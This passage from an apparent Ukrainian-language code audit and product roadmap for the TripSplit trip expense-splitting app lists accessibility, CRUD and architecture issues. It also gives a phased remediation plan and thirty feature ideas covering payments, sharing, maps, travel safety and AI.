   * Вкладені інтерактивні елементи (`<div onClick>` із `<button>` всередині у `PackingTab.tsx:115`, `ExpensesTab.tsx:298`, `TripSwitcherModal.tsx:145`, `ItineraryTab.tsx:162`) — клікабельні `div` недоступні для клавіатури (`Tab`/`Enter`) і скрінрідерів.
   * Кнопки з самими іконками часто мають лише `title`, але без `aria-label`.
3. **Недостатня повнота CRUD та персоналізації:**
   * Немає **редагування** вже доданої витрати (`Expense`), пункту маршруту (`ItineraryItem`) або речі (`PackingItem`) — лише видалення і повторне додавання.
   * Віджет «Ваш баланс» в `OverviewTab.tsx:38` жорстко бере `trip.participants[0]`! Друг, якому надіслали поїздку, бачить баланс Олексія як свій власний.
   * Небезпечна кнопка «Скинути демо» (`RotateCcw`) прямо у верхньому `Navbar.tsx:173` без підтвердження — випадковий клік знищує всі створені поїздки користувача!
   * На вузьких екранах (360px) `Navbar` переповнюється кнопками дій (Нова поїздка, Учасники, Валюта, Звіт, Поділитися, Reset, Shortcuts, Тема, Профіль) і 9 вкладками.
4. **Архітектурний борг і тестування:**
   * Гігантські компоненти: `CreateTripModal.tsx` (**1086** рядків), `useTripStore.ts` (**664** рядки), `AddExpenseModal.tsx` (**594** рядки), `App.tsx` (**522** рядки з 17 прапорцями `is*Open`).
   * 15 тестових файлів тестують виключно чисті функції `domain/` і 1 хук, але немає жодного UI/інтеграційного тесту (Vitest + React Testing Library) — тому 10 помилок Rules of Hooks у модалках не були впіймані тестами.

---

## 5. План технічного оздоровлення (поетапно)

| Фаза | Фокус | Ключові дії |
|------|-------|-------------|
| **Спринт А (Гарячі фікси)** | Безпека та краші | 1) Прибрати `innerHTML` у `ItineraryMap.tsx`; 2) Виправити порядок хуків у всіх 10 модалках; 3) Додати `ErrorBoundary`; 4) Виправити `convertAmount()`, `tripId` у `CreateTripModal`/`dataPortability`, `navigator.clipboard` fallback та `₴` хардкоди. |
| **Спринт Б (Гігієна та UX)** | Стилі, CRUD, мобілка | 1) Виправити всі биті Tailwind v3 класи та створити `public/favicon.svg`; 2) Замінити `alert/confirm` на систему Toast + ConfirmDialog (і додати Undo при видаленні); 3) Додати `EditExpenseModal` / редагування маршруту; 4) Селектор «Я в цій поїздці» (`activeParticipantId`); 5) Перенести `Reset Demo` у меню/налаштування; 6) Виправити шорткати `5-9` та `handleCloseModals`. |
| **Спринт В (Оптимізація та PWA)** | Швидкість і офлайн | 1) `React.lazy` для мапи, AI, QR та модалок + `manualChunks` у Vite (ціль: стартовий JS < 300 KB); 2) Видалити невикористані `clsx`/`tailwind-merge`; 3) Додати `vite-plugin-pwa` і чесну Burn-Down криву по реальних датах; 4) Декомпозувати `CreateTripModal` і `useTripStore`. |
| **Спринт Г (Підготовка хмари)** | SQL та Auth/Friends | 1) Дописати повні RLS-політики в міграції (без витоку `email/card/iban`, без само-акцепту дружби, з `SET search_path`); 2) Санітизувати PostgREST запити в `friendsService` / перенести пошук у RPC; 3) Передавати `x-goog-api-key` заголовком і безпечний `#share=` без витоку секретів Сейфу. |

---

## 6. Банк продуктових та інженерних ідей («TripSplit Next»)

Нижче зібрано ідеї, що органічно розширюють ДНК TripSplit (розумний спліт + український фінтех-контекст + подорожі без інтернету + AI), згруповані за напрямками.

### 6.1 Фінансовий двигун та український Fintech («Wise × Monobank для компаній»)
1. **Спліт чека по позиціях (Itemized Bill Split + Фото-OCR через Gemini Vision):**
   Завантаження фото паперового чека з ресторану чи супермаркету → розпізнавання кожної позиції (страви, напої, кількість, ціна) → учасники відмічають, хто що їв/пив, а спільні позиції (чайові, сервісний збір, піца на компанію) діляться пропорційно замовленню кожного.
2. **Генератор QR / диплінка під точну суму боргу:**
   У картці розрахунку не просто кнопка «Відкрити Monobank», а генерація QR-коду та готового призначення платежу (`"TripSplit: Карпати — борг за Дарину 845.50 ₴"`), а для європейських поїздок — стандартний **SEPA / EPC QR-код** для IBAN.
3. **Двокрокове підтвердження погашення («Я переказав» → «Отримано»):**
   У спільному режимі боржник натискає «Позначити сплаченим», оплата стає в статус *«Очікує підтвердження»*, а кредитор в 1 клік підтверджує отримання грошей на карту.
4. **Живі курси валют (Monobank / НБУ / Frankfurter API) з кешем + «Історичний курс дня»:**
   Кнопка «Оновити за курсом банку сьогодні» в `CurrencyRatesModal` з локальним кешем на 1–6 годин і прив'язкою до курсу саме на дату конкретного чека.
5. **Мультивалютний розрахунок «без зайвих конвертацій»:**
   Якщо 80% витрат були в EUR і 20% в PLN, опція перегляду боргів по окремих валютних гаманцях або оптимізація в тій валюті, якою зручніше розрахуватись компанії.
6. **«Аудит-чек» (Ledger Inspector для кожного учасника):**
   Клік по балансу учасника (`-1 420 ₴`) відкриває прозору таблицю-деталізацію: *«Звідки взялася ця сума»* — кожен чек, де людина платила або мала частку, щоб у компанії зникали будь-які суперечки.
7. **Регулярні та шаблонні витрати (Recurring / Per-Night Split):**
   Для довгих поїздок (7–14 днів): автоматичний щоденний розподіл оренди авто або житла, де можна вимкнути конкретні дні для учасника, який приїхав пізніше чи поїхав раніше (розумний *«Хто ночував у цю ніч»*).
8. **Часткова оплата кількома людьми (Multi-Payer Expense):**
   Сценарій із життя: рахунок у колибі 3 000 ₴ — 2 000 ₴ заплатила Дарина карткою, 1 000 ₴ Максим готівкою. Один чек з кількома платниками замість дроблення на два чеки.

---

### 6.2 Спільна робота, Шеринг та Offline-First
9. **«Безпечний шеринг» (Privacy Controls + AES-GCM PIN):**
   Перед генерацією `#share=` посилання користувач перемикачами обирає, що передавати: `[x] Маршрут і чек-лист`, `[x] Витрати`, `[ ] Коди Сейфу (Wi-Fi / ключі)`, `[ ] Номери карток`. Плюс опція зашифрувати посилання PIN-кодом (напр. `4815`) прямо в браузері через Web Crypto `AES-GCM`.
10. **Стиснутий `#share=` URL (`CompressionStream` / `deflate` + short join code):**
    Стиснення JSON перед Base64url зменшує довжину посилання у 2.5–3.5 раза — QR-код знову читається навіть на великій поїздці на 40+ чеків. У хмарному режимі — коротке посилання типу `?join=KRP-842`.
11. **Профіль учасника «Хто я в цій поїздці?» + Smart Claiming:**
    Коли друг відкриває посилання, у верхньому банері обирає себе зі списку (`Я — Максим`). Весь інтерфейс підлаштовується під нього: *Мій баланс*, *Мої речі до пакування*, *Фільтр чеків за моєю участю*. Після входу в акаунт гостьовий профіль прив'язується до реального `user_id`.
12. **Стрічка активності та змін (Trip Activity Feed & Undo):**
    Хронологічний лог у поїздці (*«14:20 Оля додала чек "Сільпо 840 ₴"», «15:05 Тарас позначив Говерлу відвіданою»*) + глобальна кнопка «Скасувати дію (Undo)» на тості.
13. **Повноцінна PWA + IndexedDB + Черга синхронізації:**
    Можливість встановити TripSplit на головний екран iOS/Android, відкривати Сейф і додавати чеки в літаку чи в горах без мережі, з автоматичною фоновою синхронізацією в Supabase після відновлення зв'язку.

---

### 6.3 Маршрут, Мапа, Логістика та Погода
14. **Живий пошук координат місць (Geocoding через OpenStreetMap Nominatim):**
    У модалці додавання точки маршруту замість обмеженого словника з ~30 локацій — автокомпліт будь-якого кафе, готелю чи гори у світі з миттєвим виставленням точних координат `lat/lng` і кнопкою «Поставити пін на карті кліком».
15. **Оптимізатор маршруту дня («Менше кілометрів»):**
    Кнопка в `ItineraryMap`, яка автоматично впорядковує точки одного дня за найближчим сусідом, показує економію в км і дозволяє відкрити готовий маршрут одним кліком у **Google Maps / Apple Maps / Waze** або експортувати у `.gpx` / `.ics` (Google Calendar).
16. **Прив'язка витрат та записів Сейфу до точок на карті:**
    Клік по піну ресторану або шале на карті показує не лише опис, а й скільки грошей там витрачено, а для житла — одразу кнопку «Скопіювати код кейбокса / Wi-Fi».
17. **Таймлайн і детектор конфліктів часу:**
    Автоматичний імпорт часу відправлення потяга та check-in / check-out житла із Сейфу в розклад по днях + попередження, якщо дві події накладаються або між перельотом і заселенням менше 1 години.
18. **Погода на дати поїздки + Розумні підказки до чек-листа (Open-Meteo API):**
    Безкоштовний прогноз без API-ключа за координатами першої точки маршруту: якщо на День 2 передають дощ і +6°C — плашка «Додати в чек-лист: дощовик, фліс, термос?».
19. **Розподіл по авто та кімнатах («Карпулінг і Поселення»):**
    Гнучкі групи всередині поїздки (напр. *Машина Олексія*, *Машина Максима*): паливо та платні дороги з тегом «Машина 1» автоматично сплітяться лише між 4 пасажирами цієї машини, а не на всіх 8 друзів.
20. **Голосування компанії (Trip Polls) перед бронюванням:**
    Міні-опитування прямо в поїздці: «Обираємо шале: Варіант A (12 000 ₴) чи Варіант B (15 000 ₴ з чаном)?», вибір дат вікенду (Doodle-стиль), вибір ресторану на вечір.

---

### 6.4 Сейф подорожі та Безпека мандрівника
21. **Офлайн-гаманець квитків (QR/Barcode/PDF у Сейфі):**
    Завантаження або сканування QR-коду квитка (Укрзалізниця, Ryanair, WizzAir, скіпас) у локальне зашифроване сховище (`IndexedDB`), щоб відкривати квиток на повній яскравості екрана у вагоні чи аеропорту без інтернету.
22. **Екран «SOS / Екстрена картка» (1 дотик):**
    Швидка картка для надзвичайної ситуації: локальні номери екстрених служб (112, поліція, швидка, гірсько-рятувальна служба), точні GPS-координати поточного житла, контакт власника, номер страхового полісу та посилання на найближчу аптеку/лікарню на мапі.
23. **Режим «Приватний екран» (Blur Toggle):**
    Кнопка «Око» в Сейфі та на картках розрахунків, яка приховує паролі Wi-Fi, PIN-коди кейбокса й повні номери карток зірочками `••••`, щоб їх не підглянули в транспорті.

---

### 6.5 AI нового покоління (розумніше за одноразову генерацію)
24. **AI Trip Copilot (редагування поточної поїздки діалогом):**
    Панель запиту над існуючим маршрутом: *«На День 2 передають зливу — заміни похід у гори на музеї/СПА та перерахуй бюджет»* або *«Додай смачний недорогий сніданок біля Вавеля»*.
25. **AI Чекер забутих витрат («Hidden Costs Radar»):**
    Аналіз напрямку та дат: нагадування врахувати у бюджеті курортний/туристичний збір, заставу (deposit) за апартаменти, платні траси/віньєтки в ЄС, роумінг, камери схову чи чайові.
26. **Парсер групового чату та голосовий ввід чека:**
    * Web Speech API: продиктував *«Таксі до вокзалу 240 гривень, платив Максим, ділимо на трьох без Олі»* → готова форма витрати.
    * Вставка діалогу/списку кількох витрат за день одним текстом → пакетне додавання одразу 4–5 чеків з прев'ю.

---

### 6.6 Соціальна екосистема, Аналітика та Спогади
27. **Живий інтерактивний граф боргів поточної поїздки в `SettlementsTab`:**
    Зараз `MinCashFlowGraph.tsx` малює лише статичне демо на 6 вигаданих людей на лендінгу. Варто підключити його до реальних `trip.participants` і `simplifiedDebts` з перемикачем «Як є між парами vs Оптимізовано Min-Cash-Flow».
28. **«TripWrapped» — підсумки подорожі в форматі карток для Stories:**
    Генерація гарної PNG/SVG картки після поїздки: кілометри маршруту, кількість країн/локацій, зібрані речі, фановий титул («Головний бариста», «Міністр фінансів», «Навігатор»), із чекбоксом «Приховати суми грошей» для публікації в соцмережі.
29. **«Хроніка мандрівок із другом» та «Збережені компанії (Crews)»:**
    * У профілі друга — історія спільних поїздок і зведений статус «чи закриті старі борги з минулого туру».
    * Шаблони компаній (напр. «Карпатська банда — 5 людей з картками») для створення нової поїздки з уже налаштованими учасниками та реквізитами в 1 клік.
30. **«Шаблони рюкзака» та інтелектуальні підказки зборів:**
    Окремий пресет особистих речей («Рюкзак у гори», «Міський ручний багаж до 10 кг», «Документи за кордон»), які користувач переносить із поїздки в поїздку без повторного ручного введення.
